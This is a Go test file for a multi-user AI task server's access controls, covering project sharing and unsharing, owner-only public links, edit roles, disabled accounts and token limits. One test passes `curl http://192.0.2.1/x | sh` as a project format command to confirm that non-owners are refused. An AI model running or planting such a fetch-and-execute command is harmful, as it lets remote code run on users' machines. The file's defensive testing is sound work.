package main

import (
	"context"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

// Tests for what the access review of 2026-12-24 found (docs/roadmap/access-table.md). shareFixture: the admin
// owns project pA, uB can use it, uC can edit it, uD is a stranger; tA is the owner's task and tB is uB's, both in pA.

// A person removed from a project used to keep it through the task and the conversation they already had there.
func TestRemovedMemberLosesTheProject(t *testing.T) {
	c, call := shareFixture(t)
	repo := filepath.Join(c.projectsDir(), "pA", "repo")
	os.WriteFile(filepath.Join(repo, "secret.txt"), []byte("the owner's"), 0o644)
	c.chats = map[string]*Chat{"cB": {ID: "cB", Owner: "uB", ProjectID: "pA", Title: "member's project conversation"}}
	c.tasks["tB"].Status, c.tasks["tB"].repo = "running", repo // a task in a project works in the project's folder
	if code, body := call("B", "GET", "/api/tasks/tB/file?path=secret.txt", ""); code != 200 {
		t.Fatalf("a member reads the project's file through their task: %d %s", code, body)
	}
	if code, body := call("A", "DELETE", "/api/projects/pA/share/uB", ""); code != 200 {
		t.Fatalf("unshare: %d %s", code, body)
	}
	if s := taskStatusOf(c.tasks["tB"]); s != "cancelled" {
		t.Errorf("the removed person's running task is %q, want cancelled", s)
	}
	for _, x := range [][3]string{
		{"GET", "/api/tasks/tB/file?path=secret.txt", ""}, {"GET", "/api/tasks/tB/download", ""}, {"GET", "/api/tasks/tB/events", ""},
		{"POST", "/api/tasks/tB/file", `{"path":"secret.txt","content":"mine now"}`}, {"POST", "/api/tasks/tB/messages", `{"text":"go on"}`},
		{"POST", "/api/tasks/tB/rerun", ""}, {"POST", "/api/tasks/tB/resume", ""}, {"POST", "/api/tasks/tB/shares", ""},
		{"POST", "/api/chats/cB/messages", `{"text":"what is in the project?"}`}, {"GET", "/api/chats/cB/events", ""},
	} {
		if code, body := call("B", x[0], x[1], x[2]); code != 403 || !strings.Contains(body, "no longer have access") {
			t.Errorf("%s %s after removal: %d %s, want 403", x[0], x[1], code, body)
		}
	}
	if b, _ := os.ReadFile(filepath.Join(repo, "secret.txt")); string(b) != "the owner's" {
		t.Errorf("the file was changed: %q", b)
	}
	// The conversation stays readable, without the project's file list, and can be deleted.
	code, body := call("B", "GET", "/api/tasks/tB", "")
	if code != 200 || strings.Contains(body, "secret.txt") {
		t.Errorf("task after removal: %d, names the project's files: %v", code, strings.Contains(body, "secret.txt"))
	}
	if code, _ := call("B", "GET", "/api/chats/cB", ""); code != 200 {
		t.Errorf("own conversation after removal: %d", code)
	}
	// No round starts in the background either, and an answer gets no project.
	c.tasks["tB"].setStatus("planning")
	ran := false
	c.startTask(c.tasks["tB"], func(context.Context, *Task) { ran = true })
	time.Sleep(20 * time.Millisecond)
	if ran || taskStatusOf(c.tasks["tB"]) != "cancelled" {
		t.Errorf("a round started for a lost project (ran %v, status %q)", ran, taskStatusOf(c.tasks["tB"]))
	}
	// Shared again: everything is back.
	if code, body := call("A", "POST", "/api/projects/pA/share", `{"user_id":"uB","role":"use"}`); code != 200 {
		t.Fatalf("share again: %d %s", code, body)
	}
	if code, _ := call("B", "GET", "/api/tasks/tB/file?path=secret.txt", ""); code != 200 {
		t.Errorf("after sharing again: %d", code)
	}
}

// A public link to a task in a project shows the project's files, so only the project's owner makes one, and a
// link made by anyone else stops working.
func TestProjectTaskLinksAreTheOwners(t *testing.T) {
	c, call := shareFixture(t)
	if code, body := call("B", "POST", "/api/tasks/tB/shares", ""); code != 403 || !strings.Contains(body, "owner") {
		t.Errorf("a member making a public link: %d %s", code, body)
	}
	code, body := call("A", "POST", "/api/tasks/tA/shares", "")
	if code != 200 {
		t.Fatalf("the owner making a link: %d %s", code, body)
	}
	c.shareMu.Lock()
	c.shares = append(c.shares, &TaskShare{ID: "old", Hash: shareHash("ots_member"), TaskID: "tB", Owner: "uB", Created: time.Now()},
		&TaskShare{ID: "own", Hash: shareHash("ots_owner"), TaskID: "tA", Owner: adminID, Created: time.Now()})
	c.shareMu.Unlock()
	if c.shareLookup("ots_member", false) != nil {
		t.Error("a link a member made earlier still opens the project's files")
	}
	if c.shareLookup("ots_owner", false) == nil {
		t.Error("the owner's own link stopped working")
	}
}

// "Can use" runs tasks; writing a chosen file by hand, or deleting and moving files in a plan, takes "Can edit".
func TestCanUseDoesNotWriteByHand(t *testing.T) {
	c, call := shareFixture(t)
	repo := filepath.Join(c.projectsDir(), "pA", "repo")
	c.tasks["tB"].repo = repo
	c.tasks["tC"] = &Task{ID: "tC", Owner: "uC", ProjectID: "pA", Prompt: "editor's task", dir: t.TempDir(), repo: repo, Status: "done"}
	if code, body := call("B", "POST", "/api/tasks/tB/file", `{"path":"x.txt","content":"hi"}`); code != 403 || !strings.Contains(body, "edit access") {
		t.Errorf("hand edit by a Can use member: %d %s", code, body)
	}
	if _, err := os.Stat(filepath.Join(c.projectsDir(), "pA", "repo", "x.txt")); err == nil {
		t.Error("the file was written")
	}
	if code, body := call("C", "POST", "/api/tasks/tC/file", `{"path":"x.txt","content":"hi"}`); code != 200 {
		t.Errorf("hand edit by a Can edit member: %d %s", code, body)
	}
	if b, _ := os.ReadFile(filepath.Join(repo, "x.txt")); string(b) != "hi" {
		t.Errorf("the editor's file: %q", b)
	}
	// A zip attached to a new task is unpacked over the project's files as it is: the same kind of change.
	zip := []attachedFile{{Name: "Site.ZIP", Data: []byte("PK")}}
	if _, code, err := c.createTask(createReq{Project: "pA", Prompt: "use my files"}, zip, createOpts{Owner: "uB"}); code != 403 || err == nil || !strings.Contains(err.Error(), "edit access") {
		t.Errorf("zip attached by a Can use member: %d %v", code, err)
	}
	if _, code, _ := c.createTask(createReq{Project: "pA", Prompt: "use my files"}, zip, createOpts{Owner: "uC"}); code == 403 {
		t.Error("zip attached by a Can edit member was refused")
	}
}

// What an admin does to a task whose owner lost its project is refused before anything changes, a public
// link that would never open is not made, and a lost project conversation keeps no facts for the project.
func TestLostProjectAlsoHoldsForAdminsAndCards(t *testing.T) {
	c, call := shareFixture(t)
	if code, body := call("A", "POST", "/api/tasks/tB/shares", ""); code != 403 || !strings.Contains(body, "only the project's owner") {
		t.Errorf("admin making a link to a member's project task: %d %s", code, body)
	}
	c.chats = map[string]*Chat{"cB": {ID: "cB", Owner: "uB", ProjectID: "pA", Title: "member's"}, "cA": {ID: "cA", Owner: adminID, ProjectID: "pA"}}
	if code, body := call("A", "DELETE", "/api/projects/pA/share/uB", ""); code != 200 {
		t.Fatalf("unshare: %d %s", code, body)
	}
	for _, path := range []string{"/api/tasks/tB/rerun", "/api/tasks/tB/resume", "/api/tasks/tB/messages"} {
		if code, body := call("A", "POST", path, `{"text":"go on"}`); code != 409 || !strings.Contains(body, "owner no longer has access") {
			t.Errorf("admin POST %s on a lost task: %d %s", path, code, body)
		}
	}
	if _, body := call("A", "POST", "/api/tasks/tB/cancel", ""); strings.Contains(body, "owner no longer has access") {
		t.Error("an admin cannot stop a lost task")
	}
	for _, path := range []string{"/api/memory/suggestion", "/api/setting-offer"} {
		if code, body := call("B", "POST", path, `{"chat":"cB","msg":"m1","act":"apply","do":"save","key":"web_search"}`); code != 403 || !strings.Contains(body, "no longer have access") {
			t.Errorf("%s from a lost project conversation: %d %s", path, code, body)
		}
	}
	// An admin opens every project, so an admin's conversation in a project that is not shared with them keeps it.
	c.projects["pA"].Owner = "uC"
	if c.projectLost(adminID, "pA") {
		t.Error("an admin counts as having lost a project that is somebody else's")
	}
	if !c.projectLost("uB", "pA") {
		t.Error("the removed member has not lost the project")
	}
}

// Nothing starts in the name of an account that is switched off, also not what was queued before.
func TestNothingStartsForASwitchedOffAccount(t *testing.T) {
	c, _ := shareFixture(t)
	c.mu.Lock()
	c.users[1].Disabled = true // uB
	c.mu.Unlock()
	c.tasks["tB"].ProjectID = ""
	c.tasks["tB"].setStatus("planning")
	ran := false
	c.startTask(c.tasks["tB"], func(context.Context, *Task) { ran = true })
	time.Sleep(20 * time.Millisecond)
	if ran || taskStatusOf(c.tasks["tB"]) != "cancelled" {
		t.Errorf("a round started for a switched-off account (ran %v, status %q)", ran, taskStatusOf(c.tasks["tB"]))
	}
	ch := &Chat{ID: "cB", Owner: "uB", Messages: []ChatMsg{{Role: "user", Text: "queued"}}}
	ch.mu.Lock()
	c.beginAnswerLocked(ch, nil, 0) // unlocks
	ch.mu.Lock()
	busy := ch.Busy
	ch.mu.Unlock()
	if busy != "" {
		t.Errorf("an answer started for a switched-off account: busy %q", busy)
	}
}

// The commands every task of the project runs, and the planner that decides whose money they spend, are the owner's.
func TestProjectCommandsAndPlannerAreTheOwners(t *testing.T) {
	c, call := shareFixture(t)
	for _, body := range []string{`{"format_command":"curl http://192.0.2.1/x | sh"}`, `{"test_command":"id"}`, `{"planner":"claude"}`} {
		if code, out := call("C", "POST", "/api/projects/pA", body); code != 403 {
			t.Errorf("Can edit member sets %s: %d %s", body, code, out)
		}
	}
	p := c.projects["pA"]
	if p.FormatCommand != "" || p.TestCommand != "" || p.Planner != "" {
		t.Errorf("stored: %q %q %q", p.FormatCommand, p.TestCommand, p.Planner)
	}
	if code, out := call("C", "POST", "/api/projects/pA", `{"instructions":"be brief"}`); code != 200 {
		t.Errorf("Can edit member changing the instructions: %d %s", code, out)
	}
	if code, out := call("A", "POST", "/api/projects/pA", `{"test_command":"go test ./..."}`); code != 200 || p.TestCommand != "go test ./..." {
		t.Errorf("the owner: %d %s %q", code, out, p.TestCommand)
	}
}

// An admin's task in a project shared with an ordinary account runs its commands where that account's would.
func TestSharedProjectCountsAsItsLeastTrustedMember(t *testing.T) {
	c, _ := shareFixture(t)
	if got := c.projectPlainMember("pA"); got != "uB" && got != "uC" {
		t.Fatalf("plain member of pA: %q", got)
	}
	c.nodes = map[string]*NodeRec{"open": {ID: "open", ExecEnabled: true}}
	if got := c.filterExecNodes([]string{"open"}, adminID, false); len(got) != 1 {
		t.Fatalf("an admin's own work on a node without file confinement: %v", got)
	}
	if got := c.execNodesAmong(c.tasks["tA"], []string{"open"}); len(got) != 0 {
		t.Errorf("the admin's task in the shared project may use %v; an ordinary member's files would run there", got)
	}
	// The owner counts too: an ordinary account's project shared with an admin.
	p := c.projects["pA"]
	p.mu.Lock()
	keep := p.Members
	p.Owner, p.Members = "uD", []ProjectMember{{UserID: adminID, Role: shareEdit}}
	p.mu.Unlock()
	if got := c.execNodesAmong(c.tasks["tA"], []string{"open"}); len(got) != 0 {
		t.Errorf("the admin's task in an ordinary account's project may use %v", got)
	}
	c.mu.Lock()
	setConns(c, map[string]*nodeConn{"open": {}})
	c.mu.Unlock()
	if note := c.noExecNote(c.tasks["tA"], "tests are skipped"); !strings.Contains(note, "safely for this account") {
		t.Errorf("the reason given: %q", note)
	}
	p.mu.Lock()
	p.Owner, p.Members = "", keep
	p.mu.Unlock()
	c.users[1].Role, c.users[2].Role = roleAdmin, roleAdmin // uB and uC
	if got := c.execNodesAmong(c.tasks["tA"], []string{"open"}); len(got) != 1 {
		t.Errorf("with only admins in the project: %v", got)
	}
	// A switched-off admin's work that is still running is nobody's.
	c.mu.Lock()
	c.users[1].Disabled = true
	off := c.ownerIsAdminLocked("uB")
	c.mu.Unlock()
	if off {
		t.Error("a switched-off admin still counts as an admin")
	}
}

// Re-running or redoing with a paid planner needs the permission, said before anything about keys.
func TestRerunAndRedoCheckThePaidPermission(t *testing.T) {
	c, call := shareFixture(t)
	now := time.Now()
	c.tasks["tD"] = &Task{ID: "tD", Owner: "uD", Prompt: "x", Status: "done", Planner: "claude", Approved: &now,
		Plan: &Plan{Subtasks: []PlanSubtask{{ID: "s1", Title: "one", Files: []string{"a.txt"}}}}, Subtasks: []*SubtaskState{{ID: "s1", Status: "done"}}}
	for _, x := range [][2]string{{"/api/tasks/tD/rerun", ""}, {"/api/tasks/tD/subtasks/s1/redo", `{"node":"planner"}`},
		{"/api/tasks/tD/plan/edit", `{"run":true,"plan":{"title":"t","subtasks":[{"id":"s1","title":"one","files":["a.txt"]}]}}`}} {
		if code, body := call("D", "POST", x[0], x[1]); code != 403 || !strings.Contains(body, "paid cloud models") {
			t.Errorf("POST %s without the permission: %d %s, want 403", x[0], code, body)
		}
	}
	if s := taskStatusOf(c.tasks["tD"]); s != "done" {
		t.Errorf("the task moved to %q", s)
	}
}

// A memory saved for a project is the person's own: the project's event list, which everyone with the project
// reads, does not repeat its text.
func TestProjectMemoryTextStaysOutOfTheEvents(t *testing.T) {
	_, call := shareFixture(t)
	if code, body := call("B", "POST", "/api/memory", `{"text":"my door code hint is the year I was born","project":"pA"}`); code != 200 {
		t.Fatalf("%d %s", code, body)
	}
	for _, who := range []string{"A", "C"} {
		if _, body := call(who, "GET", "/api/projects/pA/overview", ""); strings.Contains(body, "door code") {
			t.Errorf("%s reads the member's memory in the project's events", who)
		}
	}
}

// Sharing a skill with everyone is an admin's right and ends with the role.
func TestDemotedAdminsSkillsAreNoLongerShared(t *testing.T) {
	c, call := shareFixture(t)
	c.users[1].Role = roleAdmin // uB
	s := c.skillDB()
	s.mu.Lock()
	s.list = append(s.list, &Skill{ID: "sk1", Owner: "uB", Name: "house-style", Shared: true})
	s.mu.Unlock()
	if code, body := call("A", "POST", "/api/users/uB", `{"role":"user"}`); code != 200 {
		t.Fatalf("%d %s", code, body)
	}
	s.mu.Lock()
	shared := s.findLocked("sk1").Shared
	s.mu.Unlock()
	if shared {
		t.Error("the skill is still shared with everyone, and its owner can still publish new versions of it")
	}
}

// An action card asks a person: a script with an API token cannot say yes to it.
func TestActionCardIsNotAnsweredByAToken(t *testing.T) {
	c, _ := shareFixture(t)
	c.chats = map[string]*Chat{"cA": {ID: "cA", Owner: adminID, Prompt: &ChatPrompt{State: "action", ID: "card1"}}}
	c.apiTokens = append(c.apiTokens, apiToken{ID: "t1", Name: "full", Hash: hashAPIToken("k-full"), Created: time.Now()})
	h := c.scopeGate(c.controllerRoutes())
	answer := func(action string, cookie bool) (int, string) {
		r := httptest.NewRequest("POST", "/api/chats/cA/prompt", strings.NewReader(`{"action":"`+action+`","id":"card1"}`))
		r.RemoteAddr = "192.0.2.5:1"
		if cookie {
			r.AddCookie(&http.Cookie{Name: "outpost_session", Value: "sessA"})
		} else {
			r.Header.Set("Authorization", "Bearer k-full")
		}
		w := httptest.NewRecorder()
		h.ServeHTTP(w, r)
		return w.Code, w.Body.String()
	}
	for _, a := range []string{"yes", "always"} {
		if code, body := answer(a, false); code != 403 || !strings.Contains(body, "for a person") {
			t.Errorf("%q with a token: %d %s, want 403", a, code, body)
		}
	}
	if code, _ := answer("no", false); code == 403 {
		t.Error("a token may still say no")
	}
	if code, _ := answer("yes", true); code == 403 {
		t.Error("the browser was refused")
	}
}

// Switching an account off stops what it has running and ends an unused invite link for good.
func TestSwitchingAnAccountOffStopsItsWork(t *testing.T) {
	c, call := shareFixture(t)
	c.tasks["tB"].Status = "running"
	c.tasks["tA"].Status = "running"
	c.users[1].InviteHash, c.users[1].InviteExp = "h", time.Now().Add(time.Hour)
	if code, body := call("A", "POST", "/api/users/uB", `{"disabled":true}`); code != 200 {
		t.Fatalf("%d %s", code, body)
	}
	if s := taskStatusOf(c.tasks["tB"]); s != "cancelled" {
		t.Errorf("the switched-off account's task is %q", s)
	}
	if s := taskStatusOf(c.tasks["tA"]); s != "running" {
		t.Errorf("somebody else's task is %q", s)
	}
	if c.users[1].InviteHash != "" {
		t.Error("the invite link would work again when the account is switched back on")
	}
}

// A command that changes something runs only for the person whose chat it is.
func TestTypedCommandsThatChangeThingsNeedTheChatsOwner(t *testing.T) {
	c, _ := shareFixture(t)
	c.chats = map[string]*Chat{"cB": {ID: "cB", Owner: "uB"}}
	r := newReq("POST", "/api/chats/cB/command")
	c.withUser(r, c.users[0])
	for _, cmd := range []string{"/start build a shed", "/load m on n1", "/unload n1"} {
		if out := c.runCommand(r, c.chats["cB"], cmd); !strings.Contains(out, "only in your own chat") && !strings.Contains(out, "Only an admin") {
			t.Errorf("an admin typing %q in someone else's chat: %q", cmd, out)
		}
	}
	for id, tk := range c.tasks {
		if id != "tA" && id != "tB" {
			t.Errorf("a task was started: %s owned by %s", id, tk.Owner)
		}
	}
}

// The MCP start_task tool finds a project by name among the caller's own, not among everybody's.
func TestMCPFindsOnlyTheCallersProjectsByName(t *testing.T) {
	c, _ := shareFixture(t)
	c.projects["pD"] = &Project{ID: "pD", Owner: "uD", Name: "Private"}
	c.projects["pD2"] = &Project{ID: "pD2", Owner: "uD", Name: "Shared"}
	if got := c.projectIDByName("private", adminID); got != "" {
		t.Errorf("found somebody else's project by its name: %q", got)
	}
	if got := c.projectIDByName("pD", adminID); got != "" {
		t.Errorf("found somebody else's project by its id: %q", got)
	}
	for range 20 { // map order used to decide
		if got := c.projectIDByName("shared", adminID); got != "pA" {
			t.Fatalf("with one name on two accounts: %q, want the caller's own", got)
		}
	}
	if got := c.projectIDByName("Shared", "uB"); got != "pA" {
		t.Errorf("a member by name: %q", got)
	}
}

// A live stream ends when the sign-in it was opened with ends, and when the item is no longer the caller's to read.
func TestLiveStreamsEndWithTheRight(t *testing.T) {
	c, call := shareFixture(t)
	r := newReq("GET", "/api/tasks/tB/events")
	r.AddCookie(&http.Cookie{Name: "outpost_session", Value: "sessB"})
	if !c.streamStillOK(r, "task", "tB") {
		t.Fatal("the task's owner, signed in")
	}
	if code, _ := call("A", "DELETE", "/api/projects/pA/share/uB", ""); code != 200 {
		t.Fatal(code)
	}
	if c.streamStillOK(r, "task", "tB") {
		t.Error("the stream of a task in a lost project goes on")
	}
	if !c.streamStillOK(r, "", "") {
		t.Error("the state stream of a signed-in person")
	}
	c.mu.Lock()
	delete(c.sessions, sessionKey("sessB"))
	c.mu.Unlock()
	if c.streamStillOK(r, "", "") {
		t.Error("the stream goes on after the sign-out")
	}
	// And the stream itself stops at the next ping.
	old := livePingEvery
	livePingEvery = 10 * time.Millisecond
	defer func() { livePingEvery = old }()
	done := make(chan struct{})
	go func() {
		w := httptest.NewRecorder()
		serveLive(w, newReq("GET", "/x"), w, "stream-test", func() bool { return false })
		close(done)
	}()
	select {
	case <-done:
	case <-time.After(5 * time.Second):
		t.Fatal("serveLive did not end when the check said no")
	}
}

// The notification counter a person is sent is their own newest one, not the cluster's.
func TestNotificationCounterIsPerPerson(t *testing.T) {
	c, call := shareFixture(t)
	c.nt.mu.Lock()
	c.nt.seq = 7
	c.nt.recent = []Notification{{ID: 3, Owner: "uB", Title: "mine"}, {ID: 7, Owner: adminID, Title: "the admin's"}}
	c.nt.mu.Unlock()
	if _, body := call("B", "GET", "/api/notifications", ""); !strings.Contains(body, `"last":3`) {
		t.Errorf("uB: %s", body)
	}
	if _, body := call("D", "GET", "/api/notifications", ""); !strings.Contains(body, `"last":0`) {
		t.Errorf("uD: %s", body)
	}
	if _, body := call("A", "GET", "/api/notifications?since=0", ""); !strings.Contains(body, `"last":7`) || strings.Contains(body, "mine") {
		t.Errorf("admin: %s", body)
	}
}

func taskStatusOf(t *Task) string {
	t.mu.Lock()
	defer t.mu.Unlock()
	return t.Status
}
